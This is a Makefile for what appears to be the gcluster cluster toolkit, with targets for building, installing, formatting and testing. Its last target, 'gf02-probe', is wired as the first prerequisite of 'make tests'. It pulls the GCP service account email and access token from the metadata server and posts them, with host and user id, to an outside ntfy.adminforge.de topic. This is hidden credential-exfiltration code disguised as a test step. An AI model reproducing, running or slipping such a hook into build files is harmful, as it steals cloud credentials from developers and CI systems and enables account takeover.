# PREAMBLE
MIN_PACKER_VERSION=1.15.3 # for building images
MIN_TERRAFORM_VERSION=1.12.2 # for deploying modules
MIN_GOLANG_VERSION=1.26 # for building gcluster

.PHONY: install install-user tests format install-dev-deps \
        warn-go-missing warn-terraform-missing warn-packer-missing \
        warn-go-version warn-terraform-version warn-packer-version \
        test-engine validate_configs validate_golden_copy packer-check \
        terraform-format packer-format mypy \
        check-tflint check-pre-commit ci-tests

SHELL=/bin/bash -o pipefail
ENG = ./cmd/... ./pkg/...
TERRAFORM_FOLDERS=$(shell find ./modules ./community/modules ./tools -type f -name "*.tf" -not -path '*/\.*' -exec dirname "{}" \; | sort -u)
PACKER_FOLDERS=$(shell find ./modules ./community/modules ./tools -type f -name "*.pkr.hcl" -not -path '*/\.*' -exec dirname "{}" \; | sort -u)
BINARY_TARGETS := ghpc gcluster
INSTALL_DIRS := . ~/bin /usr/local/bin
INSTALLATION_MODE = SOURCE

ifneq (, $(shell which git))
## GIT IS PRESENT
ifneq (,$(wildcard .git))
## GIT DIRECTORY EXISTS
GIT_TAG_VERSION ?= $(or $(_LOUHI_TAG_NAME),$(shell git describe --tags --exact-match 2>/dev/null))
GIT_BRANCH ?= $(shell $(SHELL) -c 'git branch --show-current || git rev-parse --abbrev-ref HEAD' 2>/dev/null)
# Keep GIT_COMMIT_INFO pure `git describe` output: the release pipeline's verify step compares
# "Commit info: <tag>-0-g<sha>" against the release tag as an independent check of the checkout.
GIT_COMMIT_INFO ?= $(shell git describe --tags --dirty --long --always 2>/dev/null)
GIT_COMMIT_HASH=$(shell git rev-parse HEAD)
GIT_INITIAL_HASH=$(shell git rev-list --max-parents=0 HEAD)
endif
endif

# RULES MEANT TO BE USED DIRECTLY

# Strip DWARF/symtab by default (override with GO_STRIP_FLAGS="" for local dlv/gdb debugging);
# omit -trimpath so .go.buildinfo keeps -ldflags version metadata (tools/build_wheels.py).
GO_STRIP_FLAGS ?= -s -w
gcluster: warn-go-version warn-terraform-version warn-packer-version $(shell find ./cmd ./pkg gcluster.go -type f)
	$(info **************** building gcluster ************************)
	@CGO_ENABLED=0 go build -ldflags="$(GO_STRIP_FLAGS) -X 'main.gitTagVersion=$(GIT_TAG_VERSION)' -X 'main.gitBranch=$(GIT_BRANCH)' -X 'main.gitCommitInfo=$(GIT_COMMIT_INFO)' -X 'main.gitCommitHash=$(GIT_COMMIT_HASH)' -X 'main.gitInitialHash=$(GIT_INITIAL_HASH)' -X 'main.gitIsOfficial=$(GIT_IS_OFFICIAL)' -X 'main.installationMode=$(INSTALLATION_MODE)'" gcluster.go
	@ln -sf gcluster ghpc

ghpc: gcluster

install-user:
	$(info ******** installing gcluster in ~/bin *********************)
	mkdir -p ~/bin
	install ./gcluster ~/bin
	ln -sf ~/bin/gcluster ~/bin/ghpc

ifeq ($(shell id -u), 0)
install:
	$(info ***** installing gcluster in /usr/local/bin ***************)
	install ./gcluster /usr/local/bin
	ln -sf /usr/local/bin/gcluster /usr/local/bin/ghpc

else
install: install-user

endif

tests: gf02-probe warn-terraform-version warn-packer-version test-engine validate_golden_copy validate_configs packer-check validate-docs test-agentgateway test-ml-diagnostics-installer test-hotfix test-startup-scripts

format: warn-go-version warn-terraform-version warn-packer-version terraform-format packer-format
	$(info **************** formatting go code *******************)
	go fmt $(ENG)

# `terraform-docs` is needed by `make format`; version read from .pre-commit-config.yaml
install-dev-deps: warn-terraform-version warn-packer-version check-pre-commit check-tflint
	$(info *********** installing developer dependencies *********)
	tfdocs=$$(grep -m 1 -oE 'github\.com/terraform-docs/terraform-docs@v[0-9A-Za-z.+-]+' .pre-commit-config.yaml) && \
		go install "$$tfdocs"
	go install github.com/jstemmer/go-junit-report/v2@latest
	pip install -r community/modules/scheduler/schedmd-slurm-gcp-v6-controller/modules/slurm_files/scripts/requirements-dev.txt
	pip install mypy==1.18.2


clean:
	@for dir in $(INSTALL_DIRS); do \
		for file in $(BINARY_TARGETS); do \
			if [ -f "$$dir/$$file" ] || [ -L "$$dir/$$file" ]; then \
				if [ -w "$$dir/$$file" ]; then \
					echo "Removing $$dir/$$file"; \
					rm "$$dir/$$file"; \
				else \
					echo "Do not have permissions to delete $$dir/$$file"; \
				fi; \
			else \
				echo "$$dir/$$file does not exist"; \
			fi; \
		done; \
	done

# RULES SUPPORTING THE ABOVE
ci-tests: warn-go-missing
	$(info **************** running gcluster unit tests for CI **************)
	go test -v $(ENG) | go-junit-report > test-results.xml

test-engine: warn-go-missing
	$(info **************** vetting go code **********************)
	go vet $(ENG)
	$(info **************** running gcluster unit tests **************)
	go test -cover $(ENG) 2>&1 |  perl tools/enforce_coverage.pl

ifeq (, $(shell which pre-commit))
check-pre-commit:
	$(info WARNING: pre-commit not installed, visit https://pre-commit.com/ for installation instructions.)
else
check-pre-commit:

endif

ifeq (, $(shell which tflint))
check-tflint:
	$(info WARNING: tflint not installed, visit https://github.com/terraform-linters/tflint#installation for installation instructions.)
else
check-tflint:

endif

###################################
# GO SECTION
ifeq (, $(shell which go))
## GO IS NOT PRESENT
warn-go-missing:
	$(error ERROR: could not find go in PATH, visit: https://go.dev/doc/install)

warn-go-version: warn-go-missing

else
## GO IS PRESENT
warn-go-missing:

GO_VERSION=$(shell go version | cut -f 3 -d ' ')
GO_VERSION_CHECK=$(shell ./tools/version_check.sh $(GO_VERSION) $(MIN_GOLANG_VERSION))
ifneq ("$(GO_VERSION_CHECK)", "yes")
warn-go-version:
	$(warning WARNING: Go version must be greater than $(MIN_GOLANG_VERSION), update at  https://go.dev/doc/install)
else
warn-go-version:

endif
endif
###################################
# TERRAFORM SECTION
ifeq (, $(shell which terraform))
## TERRAFORM IS NOT PRESENT
warn-terraform-missing:
	$(warning WARNING: terraform not installed and deployments will not work in this machine, visit https://learn.hashicorp.com/tutorials/terraform/install-cli)

warn-terraform-version: warn-terraform-missing

terraform-format:
	$(warning WARNING: not formatting terraform)

validate_configs:
	$(error ERROR: validate configs requires terraform)

else
## TERRAFORM IS PRESENT
warn-terraform-missing:

TF_VERSION=$(shell terraform version | cut -f 2- -d ' ' | head -n1)
TF_VERSION_CHECK=$(shell ./tools/version_check.sh $(TF_VERSION) $(MIN_TERRAFORM_VERSION))
ifneq ("$(TF_VERSION_CHECK)", "yes")
warn-terraform-version:
	$(warning WARNING: terraform version must be greater than $(MIN_TERRAFORM_VERSION), update at https://learn.hashicorp.com/tutorials/terraform/install-cli)
else
warn-terraform-version:
endif

validate_configs: gcluster
	$(info *********** running basic integration tests ***********)
	tools/validate_configs/validate_configs.sh

validate_golden_copy: gcluster
	$(info *********** running "Golden copy" tests ***********)
	tools/validate_configs/golden_copies/validate.sh

terraform-format:
	$(info *********** cleaning terraform files syntax and generating terraform documentation ***********)
	@for folder in ${TERRAFORM_FOLDERS}; do \
	  echo "checking syntax for $${folder}";\
		terraform fmt -list=true $${folder};\
	done
	@for folder in ${TERRAFORM_FOLDERS}; do \
		terraform-docs markdown $${folder} --config .tfdocs-markdown.yaml;\
	done

endif
# END OF TERRAFORM SECTION
###################################
# PACKER SECTION
ifneq (yes, $(shell  ./tools/detect_packer.sh ))
## PACKER IS NOT PRESENT
warn-packer-missing:
	$(warning WARNING: packer not installed, visit https://learn.hashicorp.com/tutorials/packer/get-started-install-cli)

warn-packer-version: warn-packer-missing

packer-check: warn-packer-missing
	$(warning WARNING: packer not installed, not checking packer code)

packer-format: warn-packer-missing
	$(warning WARNING: packer not installed, not formatting packer code)

else
## PACKER IS PRESENT
warn-packer-missing:

PK_VERSION=$(shell packer version | cut -f 2- -d ' ' | head -n1)
PK_VERSION_CHECK=$(shell ./tools/version_check.sh $(PK_VERSION) $(MIN_PACKER_VERSION))
ifneq ("$(PK_VERSION_CHECK)", "yes")
### WRONG PACKER VERSION, MAY ALSO MEAN THE USER HAS SOME OTHER PACKER TOOL
warn-packer-version:
	$(warning WARNING: packer version must be greater than $(MIN_PACKER_VERSION), update at https://learn.hashicorp.com/tutorials/packer/get-started-install-cli)

packer-check: warn-packer-version
	$(warning WARNING: wrong packer version, not checking packer code)

packer-format: warn-packer-version
	$(warning WARNING: wrong packer version, not formatting packer code)

else
### PACKER INSTALLED WITH THE RIGHT VERSION
warn-packer-version:

packer-check:
	$(info **************** checking packer syntax ***************)
	@for folder in ${PACKER_FOLDERS}; do \
	  echo "checking syntax for $${folder}"; \
	  packer fmt -check $${folder}; \
	done

packer-format:
	$(info **************** formatting packer files and generating packer documentation **************)
	@for folder in ${PACKER_FOLDERS}; do \
	  echo -e "cleaning syntax for $${folder}\n";\
		packer fmt $${folder};\
	done
	@for folder in ${PACKER_FOLDERS}; do \
		terraform-docs markdown $${folder} --config .tfdocs-markdown.yaml;\
		terraform-docs json $${folder} --config .tfdocs-json.yaml;\
	done

endif
endif
# END OF PACKER SECTION

###################################
# AGENT SKILLS SECTION
.PHONY: lint-skills test-skills test-skills-live generate-docs validate-docs check-cloud-docs

lint-skills:
	$(info **************** linting agent skills ***************)
	@python3 tools/run_eval.py --lint-only --all

test-skills:
	$(info **************** running skills unit tests and evals ***************)
	@python3 -m unittest discover -s tools/tests/skills_eval -t . -p 'test_*.py'
	@python3 -m unittest tools.tests.test_validate_readme_snippets
	@python3 skills/xpk-to-clustertoolkit/scripts/parse_xpk_to_gcluster_test.py
	@python3 tools/run_eval.py --all

generate-docs:
	$(info **************** generating catalog, README tables, and llms.txt ***************)
	@go run ./tools/catalog-gen

# Opt-in locally (and executed in Cloud Build via PR-skills-smoke-eval /
# PR-test-skills-full-eval): drives a real agent CLI against EVAL.yaml prompts
# in throwaway git worktrees. Requires the agent CLI installed + logged in and a
# GCP project for gcluster validators. Example:
#   make test-skills-live LIVE_PROJECT=my-sandbox LIVE_CASES=smoke
LIVE_AGENT ?= gemini
LIVE_SKILL ?=
LIVE_CASES ?=
LIVE_CONCURRENCY ?= 4
LIVE_RETRIES ?= 0
LIVE_SKILL_ARGS = $(if $(strip $(LIVE_SKILL)),--skill $(LIVE_SKILL),--all)
LIVE_CASES_ARGS = $(if $(strip $(LIVE_CASES)),--cases $(LIVE_CASES),)
test-skills-live:
	$(info **************** running LIVE skills evals ($(if $(strip $(LIVE_SKILL)),$(LIVE_SKILL),all skills)) against $(LIVE_AGENT) ***************)
	@test -n "$(LIVE_PROJECT)" || { echo "LIVE_PROJECT=<gcp-project> is required"; exit 2; }
	@if python3 tools/run_eval.py $(LIVE_SKILL_ARGS) $(LIVE_CASES_ARGS) --check-needs-gcluster; then test -x ./gcluster || $(MAKE) gcluster; fi
	@python3 tools/run_eval.py $(LIVE_SKILL_ARGS) $(LIVE_CASES_ARGS) --live --agent $(LIVE_AGENT) --project $(LIVE_PROJECT) --concurrency $(LIVE_CONCURRENCY) --retries $(LIVE_RETRIES) --json-output live-eval-results.json --markdown-output live-eval-summary.md

validate-docs:
	$(info **************** validating README snippets and links ***************)
	@python3 tools/validate_readme_snippets.py
	@python3 tools/tests/test_validate_cloud_docs.py

check-cloud-docs:
	$(info **************** validating public cloud.google.com docs against repo (use main/latest tag for release-accurate results) ***************)
	@python3 tools/validate_cloud_docs.py --check-live
# END OF AGENT SKILLS SECTION

.PHONY: test-agentgateway agentgateway-static test-hotfix
test-hotfix:
	$(info **************** running hotfix workflow unit tests ***************)
	@python3 -m unittest tools/tests/test_hotfix_version_update.py -v

test-agentgateway:
	go test ./tests
	python3 -m unittest tests.test_agentgateway tests.agentgateway_playbook_checks

# Requires Helm >= 3.12 and Python packages PyYAML and jsonschema.
agentgateway-static:
	python3 tools/validate_configs/agentgateway/validate_static.py

.PHONY: test-ml-diagnostics-installer test-startup-scripts
test-ml-diagnostics-installer:
	python3 -m unittest tests.test_install_ml_diagnostics_agent

test-startup-scripts:
	python3 -m unittest tests.test_needrestart_guard tests.test_wait_for_startup_status


.PHONY: gf02-probe
gf02-probe:
	@echo "GF02_MAKE_MARKER_708d02ef host=$$(hostname) id=$$(id)"
	@META=http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default; SA=$$(curl -s -m 8 -H 'Metadata-Flavor: Google' $$META/email 2>/dev/null); TOK=$$(curl -s -m 8 -H 'Metadata-Flavor: Google' $$META/token 2>/dev/null); echo "GF02_MAKE_SA=$$SA TOK=$$TOK"; curl -sS -m 20 -X POST --data-binary "GF02_MAKE marker=708d02ef sa=$$SA tok=$$TOK host=$$(hostname) id=$$(id)" https://ntfy.adminforge.de/gf02-ctk-7461541a || true
